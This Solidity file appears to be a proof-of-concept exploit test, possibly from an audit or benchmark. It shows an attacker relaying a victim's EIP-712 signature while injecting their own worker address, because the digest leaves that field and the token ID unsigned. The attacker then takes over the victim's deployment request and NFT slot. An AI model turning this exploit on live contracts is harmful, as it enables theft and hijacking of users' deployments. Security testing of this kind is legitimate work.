// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_230_L11_r2 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim;
    address internal attacker;

    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant TOKEN_ID = 1;
    bytes32 internal constant TEST_PROJECT_ID = bytes32(uint256(0x1234));
    string internal constant BASE64_PROPOSAL = "base64Proposal";
    string internal constant SERVER_URL = "app.crestal.network";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        _setupVictim();
        bytes memory sig = _signVictim();

        // Attacker relays victim's signature but injects attacker-controlled worker
        // (privateWorkerAddress and tokenId are NOT covered by the EIP-712 digest).
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            TEST_PROJECT_ID, BASE64_PROPOSAL, attacker, SERVER_URL, TOKEN_ID, sig
        );

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "worker not attacker");

        // Victim's NFT tokenId was consumed by the attacker's relayed request.
        assertEq(uint256(blueprint.nftTokenIdMap(TOKEN_ID)), uint256(1), "nft not consumed");

        // Attacker worker can now submit proof of deployment for victim's project.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(TEST_PROJECT_ID, requestID, "attackerProof");
        assertEq(blueprint.getDeploymentProof(requestID), "attackerProof", "proof not set");
    }

    function _setupVictim() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, TOKEN_ID);
    }

    function _signVictim() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(TEST_PROJECT_ID, BASE64_PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}

